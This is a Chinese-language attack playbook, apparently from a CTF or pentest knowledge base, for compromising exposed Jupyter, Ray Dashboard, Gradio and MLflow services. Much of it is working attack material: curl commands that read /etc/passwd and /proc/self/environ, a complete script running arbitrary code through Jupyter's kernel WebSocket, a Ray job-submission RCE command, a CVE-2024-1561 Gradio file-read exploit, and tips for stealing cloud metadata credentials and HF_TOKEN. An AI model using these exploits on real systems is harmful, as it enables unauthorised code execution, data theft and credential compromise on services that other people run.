---
title: Jupyter、Ray、Gradio 与 MLflow 等 AI 数据服务的未授权访问与代码执行
categories: ["web"]
topics: ["jupyter", "ray-dashboard", "gradio", "mlflow", "未授权访问"]
signals: ["/api/contents", "/api/kernels", "8265 ray dashboard", "gradio component_server", "mlflow api/2.0"]
load_when: 遇到 Jupyter Notebook/Lab、Ray Dashboard、Gradio、MLflow 等 AI/数据科学服务暴露在 Web 上时载入
---

> **适用版本**：Jupyter Server 2.x / Notebook 6.x、Ray 1.x–2.x、Gradio 3.x–4.12、MLflow 1.x–2.x
> **最后更新**：2026-12-06
> **覆盖**：Jupyter 未授权 contents/kernels API 与内核 WebSocket 执行、nbconvert 模板注入、Ray Dashboard 作业提交、Gradio 组件调用与文件读取、MLflow artifact 读取
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：页面标题出现 `Jupyter Notebook` / `JupyterLab`、`Ray Dashboard`；或者端口落在 8888 / 8889 / 8265 / 7860 / 5000 / 4040。这类服务几乎都是「默认无认证 + 自带代码执行原语」，看到就直接打，不要先找漏洞。

```bash
# 1) Jupyter 根路径与版本
curl -s -i http://TARGET:8888/ | head -20
curl -s http://TARGET:8888/api | jq .            # 返回 {"version": "..."} 即 Server API 可达
# 2) 关键判定：未授权列目录 / 列内核
curl -s http://TARGET:8888/api/contents | jq '.content[].path'
curl -s http://TARGET:8888/api/kernels | jq '.[].id'
curl -s http://TARGET:8888/api/sessions | jq .
# 3) 读明文文件（源码、csv、config、.ipynb）
curl -s 'http://TARGET:8888/api/contents/etc/passwd?type=file&format=text' | jq -r .content
curl -s 'http://TARGET:8888/api/contents/work/train.ipynb?type=file&format=text' | jq -r .content | head
# 4) Ray Dashboard
curl -s http://TARGET:8265/api/version
curl -s http://TARGET:8265/nodes?view=summary | jq '.data.summary[0].node_id'
curl -s http://TARGET:8265/api/jobs/ | jq '.'
# 5) Gradio
curl -s http://TARGET:7860/config | jq '.dependencies[] | {id, api_name, targets}'
curl -s http://TARGET:7860/info | jq '.named_endpoints | keys'
# 6) MLflow
curl -s 'http://TARGET:5000/api/2.0/mlflow/experiments/list?max_results=50' | jq '.experiments[].experiment_id'
```

| 现象 | 推断 |
| --- | --- |
| `GET /api` 返回 `{"version": "2.x"}` 且 `/api/contents` 直接列出目录 | Jupyter Server 无 token 认证，直接可读写任意文件 |
| `/api/contents` 返回 `{"message": "Forbidden", "reason": null}` | 有认证但可能仍可用 XSRF 之外的裸 API 打，先试 `/lab?token=` 与默认 token |
| `/api/kernels` 有 id 但 `POST /api/kernels` 403 | 内核存在但创建受 XSRF 保护，直接复用已有 kernel 走 WebSocket |
| `ws://.../api/kernels/<id>/channels` 握手 101 但无响应 | 缺 `session_id` 查询参数或 header `session` 未填 uuid |
| 8265 页面能开，`/api/jobs/` 返回 `[]` | Ray Dashboard 未授权，可直接提交 job 拿命令执行 |
| Gradio 页面有 `/config`，`dependencies` 里 `api_name` 非 null | 可直接 `POST /api/predict` 或 `/call/<api_name>` 调后端函数 |
| `/component_server` 返回 200 而 `/file=` 可下载 | CVE-2024-1561 文件读取链成立 |
| MLflow 5000 端口 `/api/2.0/mlflow/experiments/list` 有数据 | MLflow 无认证，`artifact_uri` 指向的 S3/本地目录可枚举下载 |

## 核心知识点

### Jupyter 的授权模型：token 是一个可选开关

Jupyter 从 Notebook 6.x 到 Jupyter Server 2.x 都只有一层简单授权：启动时生成的 token 或 password。`jupyter notebook --ip=0.0.0.0 --NotebookApp.token=''`（6.x）与 `jupyter lab --ServerApp.token=''`（2.x）会**完全关闭认证**，此时所有 `/api/*` 对外开放且不做来源校验。容器镜像、Kaggle 式平台、`docker run -p 8888:8888 jupyter/base-notebook` 的默认启动参数是最常见的成因。同理 `c.ServerApp.password = ''`、环境变量 `JUPYTER_TOKEN=""` 也表示无认证。

一旦无认证，`/api/contents` 等价于一个以服务进程权限运行的任意文件读写 API：

- `GET /api/contents/<path>?type=file&format=text` 直接返回文件正文（文本）；
- `PUT /api/contents/<path>` 写文件（body `{"type":"file","format":"text","content":"..."}`）；
- `GET /api/contents/<dir>` 列目录，返回 `content[]` 里的 `name` / `type` / `size`。

这是整条链的入口：先读 `/etc/passwd`、`~/.jupyter/jupyter_server_config.py`、`/proc/self/environ`（经 `/api/contents/proc/self/environ?format=text`）、项目里的 `.env` 与 `*.ipynb`，再谈执行。

### 内核 WebSocket：真正的代码执行原语

Jupyter 的执行不走 HTTP，而是内核的 WebSocket 通道：

```text
kernel_id = GET /api/kernels 的第一项 或 POST /api/kernels {"name":"python3"}
ws = ws://host:8888/api/kernels/<kernel_id>/channels?session_id=<uuid4>
发送 {"header":{"msg_type":"execute_request",...},"content":{"code":"..."},"channel":"shell"}
返回 iopub: stream / execute_result / error，最后 shell: execute_reply
```

协议版本字段 `header.version` 用 `5.3`；`msg_id`/`session` 必须是新 uuid，服务端靠 `parent_header.msg_id` 回关联。只要 WebSocket 能握手，就等价于在容器里拿到一个 Python REPL——不需要任何漏洞。

### nbconvert 与 nbformat：从「能执行」到「能持久化」

`jupyter nbconvert --to html notebook.ipynb --template <模板名>` 会按模板搜索路径加载 `*.tpl`（Jinja2）。若攻击者能写文件（上一步的 `PUT /api/contents` 就能），往模板目录丢一个 `.tpl` 即得模板注入；`--execute` 则直接跑 notebook 里的 cell。另外 `.ipynb` 的 `metadata.kernelspec.name` 决定内核，`cells[].outputs` 里的 base64 图片与 `text/plain` 常是 flag 与密钥的藏身处，纯文本搜 `flag{` 比执行更快。

### CVE-2023-48022（Ray/"ShadowRay"）：作业提交即 RCE

Ray Dashboard 监听 8265，默认无认证。NVD 描述的影响范围只列了 Ray 2.6.3 与 2.8.0，可经 job submission API 远程执行任意代码；CVSS 3.1 = 9.8，CWE-918，但 CVE 打了 `disputed` 标记——厂商立场是「Ray 文档已声明不可暴露在不受控网络」，且 2.52.0 之后可选择 token 认证。实战意义不变：看到 8265 开放就是命令执行。

```text
GET  /api/version           -> {"version":"2.x","ray_version":"2.x"}
POST /api/jobs/             body {"entrypoint":"<shell 命令>","runtime_env":{...},"submission_id":"..."}
GET  /api/jobs/<submission_id>  -> status/logs
```

`runtime_env` 可指定 `working_dir`、`pip`、`env_vars`，也是把 payload 送上去的通道。字段 schema 随版本校验严格，直接照抄公开 PoC 的 body 更稳（见「需实测」标注）。

### Gradio：组件调用与 CVE-2024-1561

Gradio 把前端事件映射成后端 Python 函数调用，映射表就明写在 `/config` 里：每个 `dependencies[]` 有 `id`、`targets`、`api_name`。`api_name` 非 null 时可以 HTTP 直调：旧版 3.x 是 `POST /api/predict`（body `{"data":[...],"fn_index":N}`），4.x 是 `POST /call/<api_name>` + `GET /call/<api_name>/<event_id>` 取 SSE 结果。

`CVE-2024-1561`（影响 4.12.0 ≤ v < 4.13.0，CWE-29，CVSS 7.5）的问题在 `/component_server`：它允许用攻击者参数调用任意 `Component` 方法，借 `Block.move_resource_to_block_cache()` 把宿主机任意文件复制到临时目录，再由 `/file=` 下载。这条链对 `launch(share=True)` 暴露到公网、以及 Hugging Face Spaces 上托管的 app 同样成立。`CVE-2023-51449` 是同类文件读取的另一条路径（影响自托管与 `share=True` 场景）。

### MLflow：artifact 目录就是文件系统

MLflow tracking server 默认没有认证（要 `--app-name basic-auth` 才有）。`GET /api/2.0/mlflow/experiments/list` 列实验，`/api/2.0/mlflow/runs/search` 列 run，`/api/2.0/mlflow/artifacts/list?run_id=...&path=` 列 artifact 树，`/get-artifact?run_uuid=...&path=...` 拉文件。模型的 `artifact_uri` 常是 `s3://` 或 `file://`，前者还能顺带把云凭据轰出来。MLflow 的历史 RCE 多来自 `artifact_uri`/模型加载路径，版本相关，需实测。

Ollama 的 `/api/pull`、`/api/chat` 属同类「无认证即可用」的服务面，细节见 `knowledge/ai-security.md`。

## 攻击链与解题流程

### Step 1 指纹与版本确认

**目的**：确认是哪个服务、Server API 是否可达，避免把「有认证的 Jupyter」当成无认证瞎打。

**命令**

```bash
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET:8888/api
curl -s http://TARGET:8888/api/status | jq '.started,.last_activity'
curl -s http://TARGET:8265/api/version; curl -s http://TARGET:7860/config | head -c 300
```

**失败分支**：`/api` 返回 403 而首页 302 到 `/login?next=...`，说明启用了 token 认证；转 Step 5 的 token 猜测或转到「内核已存在但创建受限」的路径。

### Step 2 用 contents API 拿文件与线索

**目的**：把「能列目录」升级成「知道目标环境长什么样」，同时直接找 flag。

**命令**

```bash
curl -s http://TARGET:8888/api/contents | jq -r '.content[] | "\(.type)\t\(.name)"'
curl -s 'http://TARGET:8888/api/contents?type=directory' | jq -r '.content[].path'
curl -s 'http://TARGET:8888/api/contents/proc/self/environ?type=file&format=text' | jq -r .content | tr '\0' '\n'
curl -s 'http://TARGET:8888/api/contents/root/.jupyter/jupyter_server_config.py?type=file&format=text' | jq -r .content
```

**失败分支**：返回 `{"message": "Not Found"}` 时确认路径是否被 `root_dir` 限制——Jupyter 的 contents API 以启动目录为根，`..` 会被规范化掉；此时改读同目录下的 `.env`、`config.json`，或用 Step 3 直接执行代码后 `find / -name 'flag*'`。

### Step 3 通过内核 WebSocket 执行代码

**目的**：把文件读取升级为命令执行，一次拿全 flag。

**命令**

```bash
python3 jupyter_ws_exec.py http://TARGET:8888 \
  "import os,glob;print(os.popen('id;ls -la /;find / -maxdepth 4 -name \"flag*\" 2>/dev/null').read())"
```

**失败分支**：`websockets.exceptions.InvalidStatus: 403` 说明内核通道要 token（`?token=`）；握手成功但只收到 `status: starting` 说明内核还没起，重试或换 `POST /api/kernels` 新建一个 `python3` 内核。

### Step 4 需要持久化时写文件 / 改模板

**目的**：当 WebSocket 被前置代理掐断（很多反代不转发 Upgrade）时，用 HTTP 通道完成执行。

**命令**

```bash
curl -s -X PUT http://TARGET:8888/api/contents/pwn.py \
  -H 'Content-Type: application/json' \
  -d '{"type":"file","format":"text","content":"import os;os.system(\"id>/tmp/pwn\")"}'
curl -s -X POST http://TARGET:8888/api/contents/pwn.py/checkpoints   # 触发一次快照
```

**失败分支**：`PUT` 返回 403 时是 XSRF 校验——先 `GET /login` 取 `_xsrf` cookie 与页面里的隐藏字段，再带 `X-XSRFToken` 头重放；仍失败则说明 `root_dir` 只读挂载，回到 Step 3。

### Step 5 Ray Dashboard 作业提交

**目的**：8265 端口开放但 Jupyter 不在时，走 Ray 的 job submission 拿执行。

**命令**

```bash
curl -s http://TARGET:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"bash -c \"id > /tmp/ray_pwn; cat /flag* > /tmp/ray_pwn\"","runtime_env":{},"submission_id":"ctf-1"}'
curl -s http://TARGET:8265/api/jobs/ctf-1 | jq '.status,.message'
```

**失败分支**：返回 `{"detail":"Not Found"}` 说明版本较老或 dashboard 只读，改试 `GET /api/jobs/` 是否可列、`/log_proxy` 路径穿越；返回 422 是 body schema 不符，按报错的 `loc` 字段补齐（`entrypoint` 必填、`runtime_env` 需为对象）。

### Step 6 Gradio 组件直调与文件读取

**目的**：Gradio 应用本身往往就是「模型推理后端」，直调可绕过前端限制；CVE-2024-1561 可直接读盘。

**命令**

```bash
python3 gradio_pwn.py http://TARGET:7860 /etc/passwd
```

**失败分支**：`/config` 里所有 `api_name` 都是 null 时，退化为 `/queue/join` + `/queue/data` 的 SSE 流程（需要 `session_hash`）；`/component_server` 404 说明版本 ≥4.13.0 已修，转 `CVE-2023-51449` 路径或直接调 `/api/predict` 打业务逻辑。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| Notebook 6.x 无 token | `--NotebookApp.token=''` 启动 | 端点同 Server 2.x，但只有 `/api/contents`、`/api/kernels`、`/tree`；`/lab` 不存在 |
| Jupyter Server 2.x + 密码 | `ServerApp.password` 非空 | `/api` 仍可匿名读版本；`/login` 表单是 argon2 哈希，爆破性价比低，改找 `jupyter_server_config.json` |
| token 在 URL 里泄露 | 分享链接形如 `/lab?token=abc` | 从历史响应、Referer、日志、`/api/sessions` 里翻 token，再带 `?token=` 或 `Authorization: token <t>` |
| 反代不转发 Upgrade | Nginx 未配 `proxy_set_header Upgrade` | kernel WS 握手 400/502；改用 `PUT /api/contents` 写文件 + `nbconvert --execute` 间接执行 |
| XSRF 保护开启 | `disable_check_xsrf=False`（默认） | 必须带 `_xsrf` cookie 与 `X-XSRFToken` 头，两者值一致；纯 API 的 GET 不受限 |
| Ray 无 8265 但有 GCS | 只暴露 `--dashboard-port` 之外的 GCS 6379 | 连 GCS 可读集群元数据；命令执行仍需 dashboard 或 job API |
| Gradio `share=True` | 页面 JS 里有 `*.gradio.live` 域名 | 公网可达，且 Space 环境变量（HF_TOKEN、API key）在同一容器内，读盘即拿密钥 |
| Gradio 4.13+ 已修 1561 | `/component_server` 返回 404 | 改打业务接口 `/api/predict`：`fn_index` 遍历 + 构造恶意参数触发后端 `eval`/`os.system` |
| MLflow 挂 basic-auth | 启动带 `--app-name basic-auth` | 先 `POST /api/2.0/mlflow/users/create` 看是否允许匿名注册，再登录取 token |
| 容器内无出网 | 只有 Jupyter 可达 | 用 `/api/contents` 读 `/proc/self/environ` 拿云元数据地址，再用 kernel 打 IMDS `169.254.169.254` |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| `requests` | ≥2.28 | 打 REST API、复用 session cookie | 需要跟随 `/login` 的 `_xsrf` |
| `websockets` | ≥12（`websockets.sync.client`） | kernel 通道执行 | 12 以下用 `asyncio` 版 `websockets.connect` |
| `jq` | ≥1.6 | 解析 `/api/contents`、`/config` | Windows 下用 `jq.exe` 或改 `python -m json.tool` |
| `curl` | ≥7.86 | 探活与一次性请求 | 注意 `--path-as-is` 防止 `../` 被客户端规范化 |
| `nxc`/自写脚本 | 任意 | 批量扫 8888/8265/7860/5000 | 只做指纹，不做爆破 |

```python
#!/usr/bin/env python3
# jupyter_ws_exec.py —— 通过 kernel WebSocket 在 Jupyter 上执行代码
# 用法: python3 jupyter_ws_exec.py http://target:8888 "import os;print(os.popen('id').read())"
import json, sys, uuid
import requests
from websockets.sync.client import connect

BASE = sys.argv[1].rstrip("/")
CODE = sys.argv[2] if len(sys.argv) > 2 else "import os;print(os.popen('id').read())"
s = requests.Session()

kernels = s.get(f"{BASE}/api/kernels", timeout=10).json()
if isinstance(kernels, list) and kernels:
    kid = kernels[0]["id"]          # 复用已有内核，绕过"创建受限"
else:
    kid = s.post(f"{BASE}/api/kernels", json={"name": "python3"}, timeout=10).json()["id"]

ws_base = BASE.replace("http://", "ws://").replace("https://", "wss://")
sess = uuid.uuid4().hex
url = f"{ws_base}/api/kernels/{kid}/channels?session_id={sess}"
mid = uuid.uuid4().hex
req = {
    "header": {"msg_id": mid, "username": "root", "session": sess,
               "msg_type": "execute_request", "version": "5.3"},
    "parent_header": {}, "metadata": {}, "channel": "shell", "buffers": [],
    "content": {"code": CODE, "silent": False, "store_history": False,
                "user_expressions": {}, "allow_stdin": False, "stop_on_error": True},
}
with connect(url, max_size=None, open_timeout=10) as ws:
    ws.send(json.dumps(req))
    while True:
        m = json.loads(ws.recv(timeout=20))
        if m.get("parent_header", {}).get("msg_id") != mid:
            continue
        t, c = m["msg_type"], m["content"]
        if t == "stream":
            sys.stdout.write(c["text"])
        elif t == "execute_result":
            sys.stdout.write(c["data"].get("text/plain", "") + "\n")
        elif t == "error":
            sys.stderr.write("\n".join(c.get("traceback", [])) + "\n")
        elif t == "execute_reply":
            sys.stderr.write(f"[status] {c.get('status')}\n")
            break
```

```bash
#!/usr/bin/env bash
# ai_surface_sweep.sh —— 一次探 Jupyter / Ray / Gradio / MLflow 用法: ./ai_surface_sweep.sh 10.0.0.5
T=$1
curl -s -m 4 "http://$T:8888/api" | head -c 200; echo            # jupyter 版本与内核
curl -s -m 4 "http://$T:8888/api/contents" | jq -r '.content[]?.path' 2>/dev/null | head
curl -s -m 4 "http://$T:8265/api/version"; echo                  # ray dashboard
curl -s -m 4 "http://$T:7860/config" | jq -c '.dependencies[]?|select(.api_name!=null)|{id,api_name}' 2>/dev/null | head
curl -s -m 4 "http://$T:5000/api/2.0/mlflow/experiments/list?max_results=20" | jq -r '.experiments[]?|"\(.experiment_id)\t\(.name)"' 2>/dev/null
```

```python
#!/usr/bin/env python3
# gradio_pwn.py —— CVE-2024-1561: 用 /component_server 把任意文件搬进缓存再下载
# 用法: python3 gradio_pwn.py http://target:7860 /etc/passwd
import json, sys, requests
BASE, PATH = sys.argv[1].rstrip("/"), sys.argv[2]
s = requests.Session()
cfg = s.get(f"{BASE}/config", timeout=10).json()
tg = [t[0] for d in cfg.get("dependencies", []) for t in d.get("targets", []) if isinstance(t, list)]
cid = tg[0] if tg else sys.exit("[-] /config 无 component id，手工看 dependencies[].targets")
body = {"session_hash": "abc123", "component_id": cid,
        "fn_name": "move_resource_to_block_cache", "data": [PATH]}
r = s.post(f"{BASE}/component_server", json=body, timeout=15)
print("[*] component_server ->", r.status_code, r.text[:300])
tmp = r.json()  # 形如 {"data": ["/tmp/gradio/<hash>/passwd"]}；非 JSON 说明 ≥4.13.0 已修
rel = tmp.get("data", [tmp])[0] if isinstance(tmp, dict) else tmp[0]
got = s.get(f"{BASE}/file={rel}", timeout=15)
print(got.text[:2000])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「首页 200」当无认证 | `/` 返回登录页 HTML，但 `/api` 也 200 | 必须用 `/api/contents` 拿实际数据才算通；`/api` 是不鉴权的版本端点 |
| 漏掉 `?format=text` | `/api/contents/x.txt` 返回 JSON 但 `content` 为 null | 加 `type=file&format=text`；目录用 `type=directory` |
| 忽略 XSRF | `POST /api/kernels` / `PUT /api/contents` 返回 403 且 body 是 HTML | `GET /login` 取 `_xsrf` cookie，同时带 `X-XSRFToken` 头 |
| WebSocket 用 `?token=` 之外还缺 session | 101 升级成功但一直 `starting` | 用 `?session_id=<uuid4>`，且 `header.session` 填同一个 uuid |
| 复用 kernel 时不带 session 前缀 | 收到别的客户端的 `busy` 消息，输出错乱 | 用 `parent_header.msg_id` 过滤，别按 `msg_type` 就打印 |
| Ray 的 body schema 猜错 | `POST /api/jobs/` 返回 422 且 `loc` 指字段 | 按 422 报错补 `entrypoint` / 去掉多余键；`runtime_env` 必须是对象 |
| Gradio 版本误判 | `/component_server` 200 但 `data` 为空 | 先看 `GET /config` 的 `version` 字段；4.13.0 起该路由已移除 |
| 认为 Gradio `/file=` 一定要路径穿越 | `/file=/etc/passwd` 返回 403 | 正解是先 `component_server` 把文件搬进允许的临时目录，再 `/file=<返回路径>` |
| MLflow artifact 用错端点 | `/api/2.0/mlflow/artifacts/list` 404 | 老版本是 `/ajax-api/2.0/mlflow/artifacts/list`；下载用 `/get-artifact?run_uuid=&path=` |
| 以为所有 kernel 都能建 | `POST /api/kernels` 403 但 `GET` 有数据 | 优先复用列表里的 kernel id；kernel 被占用时新建一个并指定 `name: python3` |

## 进阶方向

- 内核协议层利用：`comm_open` / `comm_msg` 自定义 comm 可在不触发 `execute_request` 审计的情况下执行（需实测具体内核实现）。
- JupyterHub 与 `singleuser` 逃逸：`/hub/api/users` 无认证时的用户枚举，以及 `Spawner` 环境变量注入。
- Ray 集群的 GCS（6380/6379）与 `ray start --head` 默认无认证，可做节点加入与作业注入，详见 Ray 安全白皮书。
- Gradio + Hugging Face Spaces 的容器内 `/proc/1/environ` 常含 `HF_TOKEN`，读盘后横向到 Hub 账号。
- MLflow 的 `artifact_uri` 指向 `s3://` 时，结合 IMDS/STS 直接取云凭据；`file://` 时是纯粹的本地文件读。
- 与 `knowledge/web-websocket.md` 联动：kernel 通道是最典型的「WebSocket 即 RCE 原语」案例，可复用手写 `Sec-WebSocket-Key` 的裸 socket 客户端。

## 参考来源

- Jupyter Server REST API 文档：<https://jupyter-server.readthedocs.io/en/latest/developers/rest-api.html>（访问于 2026-12-06）
- Jupyter 消息协议（execute_request / iopub 通道）：<https://jupyter-client.readthedocs.io/en/stable/messaging.html>（访问于 2026-12-06）
- NVD：CVE-2023-48022（Ray job submission 任意代码执行，disputed）：<https://nvd.nist.gov/vuln/detail/CVE-2023-48022>（访问于 2026-12-06）
- Bishop Fox：ShadowRay（Ray 2.6.3 / 2.8.0 未授权作业提交）：<https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0>（访问于 2026-12-06）
- Ray 官方安全文档（含 token 认证与网络边界声明）：<https://docs.ray.io/en/latest/ray-security/token-auth.html>（访问于 2026-12-06）
- NVD：CVE-2024-1561（Gradio `/component_server` 任意文件读取，4.12.0 ≤ v < 4.13.0）：<https://nvd.nist.gov/vuln/detail/CVE-2024-1561>（访问于 2026-12-06）
- huntr 漏洞报告（CVE-2024-1561 原始披露与复现）：<https://huntr.com/bounties/4acf584e-2fe8-490e-878d-2d9bf2698338>（访问于 2026-12-06）
- NVD：CVE-2023-51449（Gradio 文件读取，自托管与 `share=True` 场景）：<https://nvd.nist.gov/vuln/detail/CVE-2023-51449>（访问于 2026-12-06）
- MLflow REST API 文档（experiments / runs / artifacts 端点）：<https://mlflow.org/docs/latest/rest-api.html>（访问于 2026-12-06）
